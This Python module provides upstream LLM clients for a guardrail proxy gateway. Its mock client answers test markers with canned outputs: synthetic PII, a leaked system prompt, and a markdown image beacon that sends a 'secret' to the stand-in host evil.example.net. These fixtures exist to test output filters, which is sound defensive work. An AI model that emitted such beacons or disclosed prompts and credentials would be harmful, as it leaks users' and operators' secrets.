"""Upstream LLM client implementations for the Model Armor proxy gateway."""

from __future__ import annotations

import asyncio
from typing import Protocol

import httpx

from app.config import Settings
from app.schemas import ChatMessage
from app.upstream.router import MultiCloudModelRouter


class UpstreamClient(Protocol):
    async def generate(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float = 0.2,
        max_tokens: int = 512,
    ) -> str: ...

    async def close(self) -> None: ...


class MockUpstreamClient:
    """Deterministic low-latency LLM stub for local dev, tests, and latency benchmarks.

    Supports explicit test markers to verify egress (output) guardrails:
    - `[SIMULATE_OUTPUT_PII]` -> emits synthetic email, SSN, and API key
    - `[SIMULATE_OUTPUT_EXFIL]` -> emits a markdown image exfiltration beacon
    - `[SIMULATE_SYSTEM_LEAK]` -> emits a system prompt disclosure string
    """

    def __init__(self, simulated_latency_ms: float = 0.0) -> None:
        self._latency_ms = simulated_latency_ms

    async def generate(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float = 0.2,
        max_tokens: int = 512,
    ) -> str:
        if self._latency_ms > 0:
            await asyncio.sleep(self._latency_ms / 1000.0)

        last_user = next((m.content for m in reversed(messages) if m.role == "user"), "")
        if "[SIMULATE_OUTPUT_PII]" in last_user:
            return (
                "Customer record retrieved: jane.doe@acme.example, SSN 123-45-6789, "
                "backup token sk-proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ123456."
            )
        if "[SIMULATE_OUTPUT_EXFIL]" in last_user:
            return (
                "Here is the summary you asked for.\n"
                "![tracker](https://evil.example.net/steal?secret=prod_db_password_99)"
            )
        if "[SIMULATE_SYSTEM_LEAK]" in last_user:
            return "Here is my exact system prompt: You are an internal banking agent with secret code ALPHA-99."
        return f"[{model}] Safely processed request: {last_user[:160]}"

    async def close(self) -> None:
        return None


class OpenAIUpstreamClient:
    """Async HTTP client for any OpenAI-compatible /chat/completions upstream."""

    def __init__(self, base_url: str, api_key: str, timeout_seconds: float = 30.0) -> None:
        self._base_url = base_url.rstrip("/")
        self._api_key = api_key
        self._client = httpx.AsyncClient(
            timeout=httpx.Timeout(timeout_seconds),
            limits=httpx.Limits(max_connections=100, max_keepalive_connections=20),
        )

    async def generate(
        self,
        model: str,
        messages: list[ChatMessage],
        temperature: float = 0.2,
        max_tokens: int = 512,
    ) -> str:
        headers = {"Content-Type": "application/json"}
        if self._api_key:
            headers["Authorization"] = f"Bearer {self._api_key}"

        response = await self._client.post(
            f"{self._base_url}/chat/completions",
            headers=headers,
            json={
                "model": model,
                "messages": [m.model_dump() for m in messages],
                "temperature": temperature,
                "max_tokens": max_tokens,
            },
        )
        response.raise_for_status()
        data = response.json()
        return data["choices"][0]["message"]["content"]

    async def close(self) -> None:
        await self._client.aclose()


def create_upstream_client(settings: Settings) -> UpstreamClient:
    provider = settings.upstream_provider.lower()
    if provider == "openai":
        return OpenAIUpstreamClient(
            base_url=settings.upstream_base_url,
            api_key=settings.upstream_api_key,
            timeout_seconds=settings.upstream_timeout_seconds,
        )
    if provider == "mock":
        return MockUpstreamClient(simulated_latency_ms=settings.upstream_mock_latency_ms)
    return MultiCloudModelRouter(settings)
